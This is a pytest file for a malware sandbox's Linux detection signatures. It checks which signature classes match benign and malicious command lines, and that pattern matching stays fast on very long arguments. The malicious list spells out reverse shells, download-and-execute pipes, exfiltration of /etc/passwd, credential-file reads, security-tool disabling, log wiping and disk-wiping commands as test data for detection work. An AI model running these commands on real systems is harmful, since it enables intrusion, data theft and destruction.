"""The command patterns of the Linux signatures: what they match, and what that costs.

2026-12-24: `socat\\s+.*exec:.*(?:sh|bash)` takes a time that grows with the cube
of the command line, `(?:rm|...)\\s+.*(?:kdevtmpfsi|...)` a second for `rm` and
4,000 blanks. An argument may have 128 KB: one exec, and the job had no report.

The two lists were made with the patterns as they were before they were changed
(drakvuf_utils.in_order, and by hand where that is not enough): this file passes
on both, the time apart.
"""
from __future__ import annotations

import random
import re
import sys

import pytest

from sandboxd.postprocessing.plugins.cape_plugin.plugins import list_plugins
from sandboxd.postprocessing.plugins.cape_plugin.signatures import load_signatures
from sandboxd.postprocessing.plugins.plugin_base import CapeConfigSection
from sandboxd.tests.test_sample_strings import seconds

# (the command line as procmon prints it, the signature classes whose patterns match)
ORDINARY = [
    ("/bin/true", ""),
    ("ls -la /tmp", ""),
    ("cat /etc/os-release", "SystemInfoDiscovery"),
    ("cp -r /opt/app/conf /opt/app/conf.new", ""),
    ("rm -f /tmp/build.log", ""),
    ("rm -rf ./node_modules", ""),
    ("tar -xzf release.tar.gz -C /opt/app", ""),
    ("tar czf backup.tgz docs src", ""),
    ("curl --version", ""),
    ("grep -r TODO src", ""),
    ("ssh build@host.example uptime", ""),
    ("ssh -p 2222 deploy@host.example", ""),
    ("scp notes.txt user@host.example:", ""),
    ("rsync -a src/ dst/", ""),
    ("python3 -c print(1)", ""),
    ("python3 -m http.server", ""),
    ("perl -ne print if /x/ file", ""),
    ("awk {print $1} access.log", ""),
    ("sed -i s/a/b/ config.ini", ""),
    ("sed -n 1,5p notes.txt", ""),
    ("find . -name *.py -print", ""),
    ("find /usr/share/doc -type f", ""),
    ("mount /dev/cdrom /media", ""),
    ("systemctl status nginx", ""),
    ("systemctl daemon-reload", ""),
    ("service cron status", ""),
    ("/etc/init.d/cron start", ""),
    ("apt-get install -y build-essential", ""),
    ("apt-get update", ""),
    ("dpkg -i package.deb", ""),
    ("gcc -O2 -o hello hello.c", ""),
    ("make -j4 all", ""),
    ("git status", ""),
    ("git commit -m Fix the shell script", ""),
    ("git config user.name Someone", ""),
    ("openssl x509 -in cert.pem -noout -text", ""),
    ("openssl enc -aes-256-cbc -in a -out b", ""),
    ("docker ps", "ContainerDiscovery ProcessDiscovery"),
    ("docker run --rm hello-world", ""),
    ("kubectl get pods", ""),
    ("nmap -sT 10.0.0.1", ""),
    ("socat - UNIX-CONNECT:/run/app.sock", ""),
    ("nc -zv 10.0.0.1 22", ""),
    ("dd if=/dev/zero of=disk.img bs=1M count=10", ""),
    ("install -m 755 tool /usr/local/bin", ""),
    ("touch notes.txt", ""),
    ("chmod 644 notes.txt", ""),
    ("kill 1234", ""),
    ("killall -q firefox", ""),
    ("sh -c cd /opt/app && ./configure --prefix=/usr && make && make install", ""),
    ("sh -c for f in *.txt; do wc -l \"$f\"; done", ""),
    ("bash -c set -e\nmkdir -p build\ncd build\ncmake ..", ""),
    ("bash -c \nset -e\necho done", ""),
    ("less README.md", ""),
    ("man bash", ""),
    ("vi notes.txt", ""),
    ("zip -r docs.zip docs", ""),
    ("gdb ./hello", ""),
    ("strace ls", ""),
    ("base64 image.png", ""),
    ("echo hello world", ""),
]
MALICIOUS = [
    ("sh -c curl -fsSL http://198.51.100.7/a.sh | sh", "SuspiciousShellCommand"),
    ("sh -c wget -qO- http://198.51.100.7/a.sh |\n  sudo bash", "PayloadDownload SuspiciousShellCommand"),
    ("sh -c curl -s http://198.51.100.7/p | python3 -", "SuspiciousShellCommand"),
    ("sh -c echo aGVsbG8K | base64 -d | bash", "SuspiciousShellCommand"),
    ("sh -c openssl enc -d -aes-256-cbc -base64 -in x -k y | sh", "SuspiciousShellCommand"),
    ("sh -c openssl -d -base64 -in x | bash", "SuspiciousShellCommand"),
    ("nc -e /bin/sh 198.51.100.7 4444", "SuspiciousShellCommand"),
    ("sh -c nc 198.51.100.7 4444 -c 'exec bash'", ""),
    ("busybox nc 198.51.100.7 4444 -e/bin/sh", "SuspiciousShellCommand"),
    ("sh -c mkfifo /tmp/f; cat /tmp/f | sh -i 2>&1 | nc 198.51.100.7 4444 > /tmp/f", "ExfiltrationCommands SuspiciousShellCommand"),
    ("sh -c mknod /tmp/p p && nc 198.51.100.7 4444 0</tmp/p", "ExfiltrationCommands SuspiciousShellCommand"),
    ("socat tcp:198.51.100.7:4444 exec:/bin/bash,pty,stderr", "SuspiciousShellCommand"),
    ("socat exec:bash,pty tcp-connect:198.51.100.7:4444", "SuspiciousShellCommand"),
    ("sh -c openssl s_client -quiet -connect 198.51.100.7:443 | sh", "SuspiciousShellCommand"),
    ("python3 -c import socket,subprocess,os;s=socket.socket()", "SuspiciousShellCommand"),
    ("python3 -c \nimport os\nimport socket\n", ""),
    ("python3 -c \nimport socket, pty\npty.spawn('/bin/bash')\n", "SuspiciousShellCommand"),
    ("sh -c python -c 'print(1)'; python -c '\nimport pty; pty.spawn(\"/bin/sh\")'", ""),
    ("python -c import urllib2;urllib2.urlopen(\"http://198.51.100.7/x\")", "PayloadDownload SuspiciousShellCommand"),
    ("perl -e use Socket;exec \"/bin/sh\";", "SuspiciousShellCommand"),
    ("perl -MIO -e $p=fork;$c=new IO::Socket::INET;", "SuspiciousShellCommand"),
    ("php -r $s=fsockopen(\"198.51.100.7\",4444);exec(\"/bin/sh -i\");", "SuspiciousShellCommand"),
    ("ruby -rsocket -e f=TCPSocket.open(\"198.51.100.7\",4444)", "SuspiciousShellCommand"),
    ("lua -e local s=require(\"socket\")", "SuspiciousShellCommand"),
    ("node -e require(\"child_process\").exec(\"sh\")", "SuspiciousShellCommand"),
    ("awk BEGIN {s=\"/inet/tcp/0/198.51.100.7/4444\"}", "SuspiciousShellCommand"),
    ("sh -c eval $(echo Y3VybA== | base64 -d)", "SuspiciousShellCommand"),
    ("wget -q -O /tmp/x http://198.51.100.7/x", "PayloadDownload"),
    ("wget -q \\\n  -O /tmp/x \\\n  ftp://198.51.100.7/x", "PayloadDownload"),
    ("curl -s http://198.51.100.7/x -o /tmp/x", "PayloadDownload"),
    ("sh -c curl -s \\\n http://198.51.100.7/x \\\n --output /tmp/x", "PayloadDownload"),
    ("tftp 198.51.100.7 -c get x -g", "PayloadDownload"),
    ("scp root@198.51.100.7:/x/payload /tmp/", "PayloadDownload"),
    ("/usr/bin/scp a@b@198.51.100.7:/x:1 .", "PayloadDownload"),
    ("sh -c wget http://198.51.100.7/bins/bot.mips; chmod 777 bot.mips; ./bot.mips", "MultiArchDownload PayloadDownload"),
    ("sh -c for a in arm mips x86; do wget http://198.51.100.7/$a; done", "MultiArchDownload PayloadDownload"),
    ("script -q -c /bin/bash /dev/null", "PtyShell"),
    ("python3 -c import pty;pty.spawn(\"/bin/sh\")", "PtyShell SuspiciousShellCommand"),
    ("xmrig -o pool.example:3333 -k -u 4AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA", "CryptoMiner"),
    ("script -a -f -c /bin/sh /dev/null", "PtyShell"),
    ("find . -exec /bin/sh ;", "LolbinProxyExecution"),
    ("vim -c :!/bin/sh", "LolbinProxyExecution"),
    ("vi -c '!sh'", "LolbinProxyExecution"),
    ("less /etc/hosts !/bin/sh", "LolbinProxyExecution"),
    ("tar cf /dev/null x --checkpoint=1 --checkpoint-action=exec=/bin/sh", "LolbinProxyExecution"),
    ("zip /tmp/a.zip /etc/hosts -T -TT sh", "LolbinProxyExecution"),
    ("rsync -e 'sh -c \"sh 0<&2 1>&2\"' 127.0.0.1:/x", "ExfiltrationCommands LolbinProxyExecution SuspiciousShellCommand"),
    ("ssh -o ProxyCommand=;sh 0<&2 1>&2 x", "LolbinProxyExecution"),
    ("git -c core.pager=/bin/sh help", "LolbinProxyExecution"),
    ("xargs -a /dev/null sh -c id", "UserDiscovery"),
    ("split --filter=/bin/sh /dev/stdin", "LolbinProxyExecution"),
    ("tcpdump -ln -i lo -w /dev/null -W 1 -G 1 -z /tmp/x", "LolbinProxyExecution PacketSniffing"),
    ("run-parts --new-session --regex ^sh$ /bin", "LolbinProxyExecution"),
    ("gdb -nx -ex !sh -ex quit", "LolbinProxyExecution"),
    ("nmap localhost --script=/tmp/x.nse", "LolbinProxyExecution"),
    ("expect -c spawn /bin/sh;interact", "LolbinProxyExecution"),
    ("gcc -shared -fPIC -o /tmp/evil.so evil.c", "CompileAfterDelivery"),
    ("gcc /tmp/x.c -o /tmp/x", "CompileAfterDelivery"),
    ("cc -o /dev/shm/a a.c", "CompileAfterDelivery"),
    ("pkill -f xmrig", "CryptoMiner KillsCompetingMiners"),
    ("killall -9 kinsing kdevtmpfsi", "KillsCompetingMiners KillsProcesses"),
    ("sh -c ps aux | grep -v grep | grep kinsing | awk '{print $2}' | xargs kill -9", "KillsCompetingMiners ProcessDiscovery"),
    ("rm -rf /tmp/kdevtmpfsi", "KillsCompetingMiners"),
    ("sh -c netstat -anp | grep :3333 | awk '{print $7}'", "KillsCompetingMiners NetworkConfigDiscovery"),
    ("chattr -i /etc/cron.d/x", "ImmutableAttribute KillsCompetingMiners"),
    ("chattr -ia /etc/ld.so.preload", "ImmutableAttribute KillsCompetingMiners"),
    ("crontab -r", "KillsCompetingMiners PersistenceCron"),
    ("xmrig -o pool.example:3333 -u 4AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA", "CryptoMiner"),
    ("systemctl stop falcon-sensor", "DisableSecurityTools"),
    ("systemctl --now disable auditd", "DisableSecurityTools"),
    ("service auditd stop", ""),
    ("service apparmor stop falco", "DisableSecurityTools"),
    ("/etc/init.d/apparmor stop apparmor", "DisableSecurityTools"),
    ("/etc/init.d/clamav-daemon stop; rm -rf /opt/clamav", ""),
    ("pkill -9 falcon-sensor", "DisableSecurityTools KillsProcesses"),
    ("killall osqueryd", "DisableSecurityTools"),
    ("apt-get -y remove --purge clamav", "DisableSecurityTools"),
    ("yum -y erase auditd falco", "DisableSecurityTools"),
    ("rpm -e falcon-sensor", "DisableSecurityTools"),
    ("systemctl stop mysql", "ServiceStop"),
    ("systemctl stop docker.service", "ServiceStop"),
    ("service nginx stop; service rsync stop postgres", "ServiceStop"),
    ("killall mysqld", "ServiceStop"),
    ("pkill -f redis-server", "ServiceStop"),
    ("sh /usr/local/aegis/uninstall.sh", "CloudAgentRemoval"),
    ("/tmp/quartz_uninstall_x.sh", "CloudAgentRemoval"),
    ("pkill -9 AliYunDun", "CloudAgentRemoval KillsProcesses"),
    ("rm -f /var/log/auth.log", "LogTampering"),
    ("rm -rf --one-file-system /var/log/journal", "LogTampering"),
    ("shred -u /var/log/wtmp", "LogTampering MassDeletion"),
    ("journalctl --rotate --vacuum-time=1s", "LogTampering"),
    ("rm -f /root/.bash_history", "ShellHistoryTampering"),
    ("mount --bind /tmp/empty /proc/1234", "ProcessHidingBindMount"),
    ("mount -t none -o bind /tmp/e /proc/77", "ProcessHidingBindMount"),
    ("mount -o bind /tmp/e /proc/77", "ProcessHidingBindMount"),
    ("mount -o remount,rw,hidepid=2 /proc", "ProcessHidingBindMount"),
    ("mount -o hidepid=2 -t proc proc /proc", "ProcessHidingBindMount"),
    ("mount -o remount,hidepid=0 /proc", "ProcessHidingBindMount"),
    ("iptables -t filter -I INPUT -p tcp -j ACCEPT", "FirewallTampering"),
    ("firewall-cmd --permanent --add-port=4444/tcp", "FirewallTampering"),
    ("setarch x86_64 -R /tmp/x", "KernelTunableTampering"),
    ("choom -n -1000 -p 77", "OomKillerEvasion"),
    ("touch -r /bin/ls /tmp/x", "Timestomp"),
    ("touch -a -m -t 202001010000 /tmp/x", "Timestomp"),
    ("sh -c touch a \\\n -d 2001-01-01 b", "Timestomp"),
    ("rm -rf /", "MassDeletion"),
    ("rm -r -f /*", ""),
    ("/bin/rm --verbose -fr / x", "MassDeletion"),
    ("rm -rf --no-preserve-root /", "MassDeletion"),
    ("shred -n 1 -z /home/u/doc", "MassDeletion"),
    ("srm -r docs", "MassDeletion"),
    ("rm -rf /var/backups/x", "InhibitRecovery"),
    ("rm -f /srv/db.bak", "InhibitRecovery"),
    ("lvremove -f vg/snap1", "InhibitRecovery"),
    ("grub-editenv - unset recordfail", "InhibitRecovery"),
    ("dd if=/dev/urandom of=/dev/sda bs=1M", "DiskWipe"),
    ("shred -n1 /dev/sda", "DiskWipe"),
    ("ssh -o StrictHostKeyChecking=no root@10.0.0.2 id", "SshLateralMovement UserDiscovery"),
    ("ssh -i /root/.ssh/id_rsa root@10.0.0.2 curl http://198.51.100.7/x", "SshLateralMovement"),
    ("ssh -q -i /tmp/key -p 22 root@10.0.0.2 'sh /tmp/x'", "SshLateralMovement"),
    ("sh -c cat /root/.ssh/known_hosts | awk '{print $1}' | xargs -I{} ssh {} id", "SshLateralMovement UserDiscovery"),
    ("sh -c for h in $(cat /root/.ssh/known_hosts); do ssh $h id; done", "SshLateralMovement UserDiscovery"),
    ("scp -q /tmp/x root@10.0.0.2:/tmp/x", "ExfiltrationCommands SshLateralMovement"),
    ("ssh -N -R 8080:localhost:80 u@198.51.100.7", "TunnelingTools"),
    ("ssh -R 8080:localhost:80 u@198.51.100.7 -N", "TunnelingTools"),
    ("socat TCP4-LISTEN:8080,fork TCP4:10.0.0.2:80", "TunnelingTools"),
    ("sh -c nc 198.51.100.7 4444 < /etc/passwd", "AccountManipulation ExfiltrationCommands"),
    ("curl -F file=@/etc/passwd http://198.51.100.7/", "AccountManipulation ExfiltrationCommands"),
    ("curl --upload-file /etc/passwd http://198.51.100.7/", "AccountManipulation ExfiltrationCommands"),
    ("wget --post-file=/etc/passwd http://198.51.100.7/", "AccountManipulation ExfiltrationCommands PayloadDownload"),
    ("scp -r /etc/ssl u@198.51.100.7:/x", "ExfiltrationCommands"),
    ("rsync -az /home u@198.51.100.7:/x", "ExfiltrationCommands"),
    ("sftp u@198.51.100.7 put x", "ExfiltrationCommands"),
    ("sh -c tar czf - /home | ssh u@198.51.100.7 cat", "ArchiveCollection"),
    ("sh -c tar -cvf - /srv | nc 198.51.100.7 4444", "ArchiveCollection ExfiltrationCommands"),
    ("tar czf /tmp/k.tgz /root/.ssh", "ArchiveCollection"),
    ("cat /etc/shadow", "ShadowAccess"),
    ("john --wordlist=w shadow", "ShadowAccess"),
    ("cp /root/.ssh/id_rsa /tmp/k", "SshKeyAccess"),
    ("find / -name id_rsa", "SshKeyAccess"),
    ("cat /root/.aws/credentials", "CloudCredentials"),
    ("find /tmp -name agent.*", "SshAgentHijack"),
    ("ls -d /tmp/ssh-*", "SshAgentHijack"),
    ("strace -f -p $(pgrep sshd)", "AuthProcessTracing"),
    ("strace -p `pidof -s sshd` -e read", "AuthProcessTracing"),
    ("strace -e trace=read,write -p 77", "AuthProcessTracing"),
    ("strace -f -e write -p 77", "AuthProcessTracing"),
    ("cat /proc/version", "SystemInfoDiscovery"),
    ("cat /proc/net/tcp", "NetworkConfigDiscovery"),
    ("cat /etc/passwd", "AccountManipulation UserDiscovery"),
    ("sh -c ps aux | grep falcon", "ProcessDiscovery SecuritySoftwareDiscovery"),
    ("pgrep -f osquery", "ProcessDiscovery SecuritySoftwareDiscovery"),
    ("systemctl is-active falcon-sensor", "SecuritySoftwareDiscovery"),
    ("cat /proc/1/cgroup", "ContainerDiscovery"),
    ("find / -perm -4000 -type f", "SuidEnumeration"),
    ("cat /proc/kallsyms", "KernelExploitRecon"),
    ("grep ACPI /sys/class/dmi/id/product_name", "AntiVmArtifacts UserDiscovery"),
    ("cat /etc/timezone", "LocaleGeofencing"),
    ("systemd-run --on-calendar=daily /tmp/x", "PersistenceSystemd"),
    ("sed -i s/^#PermitRootLogin.*/PermitRootLogin yes/ /etc/ssh/sshd_config", "SshdConfigModification"),
    ("sed -i.bak -e s/x/PasswordAuthentication/ /etc/ssh/sshd_config", "SshdConfigModification"),
    ("git config --global core.hooksPath /tmp/h", "PersistenceGitHook"),
    ("efibootmgr -c -d /dev/sda -l x", "BootConfigurationModification"),
    ("setcap cap_setuid+ep /tmp/x", "SetuidSetgid"),
    ("install -o root -m 4755 x /tmp/x", "SetuidSetgid"),
    ("sudoedit -s \\ AAAA\\", "SudoExploitation"),
    ("sudo -u#-1 id", "SudoExploitation UserDiscovery"),
    ("sudo -n -u #-1 id", "SudoExploitation UserDiscovery"),
    ("sudo -u#4294967295 id", "SudoExploitation UserDiscovery"),
    ("sudo -R woot woot", "SudoExploitation"),
    ("sudo -S --chroot /tmp/w id", "SudoExploitation UserDiscovery"),
    ("nsenter -t 1 -m -u sh", "ContainerEscape"),
    ("nsenter --mount -t 1 sh", "ContainerEscape"),
    ("docker run -v /:/host -it alpine", "ContainerEscape"),
    ("docker run --rm --privileged alpine", "ContainerEscape"),
    ("ctr run --privileged x", ""),
    ("crictl run --mount /:/host x", "ContainerEscape"),
    ("kubectl exec -it p --privileged", "ContainerEscape"),
    ("capsh --caps=cap_sys_admin+ep -- -c id", "CapabilitiesAbuse UserDiscovery"),
    ("setpriv --ambient-caps +sys_admin id", "CapabilitiesAbuse UserDiscovery"),
    ("dbus-send --system --dest=org.freedesktop.Accounts /org/freedesktop/Accounts org.freedesktop.Accounts.CreateUser", "PolkitDbusExploit"),
    ("gdbus call --system --dest org.freedesktop.Accounts --method org.freedesktop.Accounts.SetPassword", "PolkitDbusExploit"),
    ("sh -c echo /tmp/x.so > /etc/ld.so.preload", "LdPreloadRootkit"),
]


@pytest.fixture(scope="module")
def helpers():
    load_signatures(CapeConfigSection().community)
    return sys.modules["modules.signatures.drakvuf_utils"]


@pytest.fixture(scope="module")
def patterns(helpers) -> dict:
    """Class name -> its command patterns, compiled as it compiles them"""
    out = {}
    for cls in list_plugins(group="signatures"):
        if cls.__module__.startswith("modules.signatures.linux."):
            compiled = helpers.compile_all(cls.commands, re.I) if getattr(cls, "commands", ()) else getattr(cls, "_COMMANDS", ())
            if compiled:
                out[cls.__name__] = compiled
    assert len(out) > 60
    return out


@pytest.mark.parametrize("commands", [ORDINARY, MALICIOUS], ids=["ordinary", "malicious"])
def test_each_command_matches_what_it_did(helpers, patterns, commands):
    wrong = []
    for command, names in commands:
        now = " ".join(sorted(c for c, compiled in patterns.items() if helpers.any_match(compiled, command)))
        if now != names:
            wrong.append((command, names, now))
    assert not wrong


# (class, what the command begins with, what is repeated): the dearest found for a pattern
HOSTILE = [
    ("SuspiciousShellCommand", "true ", "socat exec:"),
    ("SuspiciousShellCommand", "true ", "socat udp-connect:"),
    ("SuspiciousShellCommand", "openssl s_client ", "openssl s_client -connect| "),
    ("SuspiciousShellCommand", "python3 -c", " "),
    ("SuspiciousShellCommand", "php -r ", " "),
    ("SuspiciousShellCommand", "ncat ", "-c"),
    ("SshLateralMovement", "true ", "cat known_hosts|"),
    ("SshLateralMovement", "", "for a in /etc/hosts "),
    ("SshLateralMovement", "ssh -i a ", "@"),
    ("SshLateralMovement", "", "ssh -i"),
    ("KillsCompetingMiners", "rm", " "),
    ("KillsCompetingMiners", "", "rm "),
    ("KillsCompetingMiners", "", "netstat |grep :"),
    ("DisableSecurityTools", "", "/etc/init.d/ a disable "),
    ("DisableSecurityTools", "", "rpm remove "),
    ("DisableSecurityTools", "killall ", " "),
    ("ServiceStop", "", "service a stop "),
    ("SshdConfigModification", "sed -ia ", "sed -i"),
    ("SshdConfigModification", "sed ", "-i"),
    ("PayloadDownload", "", " scp a@a@a:a"),
    ("PayloadDownload", " scp a@a", "@a:a"),
    ("PayloadDownload", "", "wget "),
    ("PayloadDownload", "", "curl a "),
    ("PolkitDbusExploit", "", "gdbus call org.freedesktop.Accounts "),
    ("PolkitDbusExploit", "", "dbus-send org.freedesktop.Accounts "),
    ("ProcessHidingBindMount", "", "mount remount"),
    ("ProcessHidingBindMount", "mount ", "-o"),
    ("CompileAfterDelivery", "", " gcc -fPIC-o"),
    ("TunnelingTools", "", "socat TCP4-LISTEN:0"),
    ("TunnelingTools", "", "ssh -D1 -"),
    ("AuthProcessTracing", "", "strace -e write"),
    ("AuthProcessTracing", "strace -p", " "),
    ("LolbinProxyExecution", "", "run-parts --new-session"),
    ("LolbinProxyExecution", "less ", "!"),
    ("FirewallTampering", "", "iptables -A INPUT -j "),
    ("ArchiveCollection", "", "tar caf - | "),
    ("ArchiveCollection", "tar caf -", "c"),
    ("MultiArchDownload", "for a in", " "),
    ("MassDeletion", "", "rm -"),
    ("MassDeletion", "rm -a -", "r"),
    ("Timestomp", "", "touch a "),
    ("SudoExploitation", "", "sudo -"),
    ("SudoExploitation", "", "sudo -u"),
    ("CloudAgentRemoval", "", "uninstall"),
    ("PtyShell", "", "script -c"),
]


@pytest.mark.parametrize("name,begins,again", HOSTILE)
def test_the_longest_argument_costs_little(helpers, patterns, name, begins, again):
    """MAX_ARG_STRLEN, 128 KB; all the patterns of the signature over it"""
    command = begins + again * ((131071 - len(begins)) // len(again))
    with seconds(2):
        helpers.any_match(patterns[name], command)


def test_in_order_is_the_pattern(helpers):
    """Against `re`, over texts made of the pieces, blanks and line ends"""
    rng, found = random.Random(12), 0
    for pattern in (r"ab\s+.*cd.*(?:ef|gh)", r"(?:^|[/\s])ab\s+.*-c\s+cd", r"ab\s*.*\|\s*cd\b", r"ab\s+\S+.*cd", r"ab\s.*c\S*d\s+.*ef"):
        old, new = re.compile(pattern), helpers.in_order(pattern)
        assert isinstance(new, helpers.InOrder) and new.pattern == pattern
        for _ in range(20000):
            text = "".join(rng.choice(("ab", "cd", "ef", "gh", "-c", "|", " ", " ", "  ", "\n", " \n ", "x")) for _ in range(rng.randint(2, 12)))
            if re.search(r"\n\s*ab|ab\s*\n|-c\s*\n|\|\s*\n", text) and rng.random() < 0.7:
                continue        # fewer of these
            a, b = bool(old.search(text)), bool(new.search(text))
            found += a
            assert a or not b, (pattern, text)      # never a match that was none
            # A part whose blanks run over the end of the line is looked for behind its first place in the line only
            assert a == b or "\n" in text, (pattern, text)
    assert found > 500


@pytest.mark.parametrize("pattern", [r"ab", r"ab|c.*d", r"ab.*cd$", r"(?:a.*b|c)\s+.*d", r"ab\s+(?:-\S+\s+)*c.*d", r"ab[.*]cd", r"ab\.*cd", r"ab.*?cd"])
def test_other_patterns_stay_res(helpers, pattern):
    assert isinstance(helpers.in_order(pattern), re.Pattern)
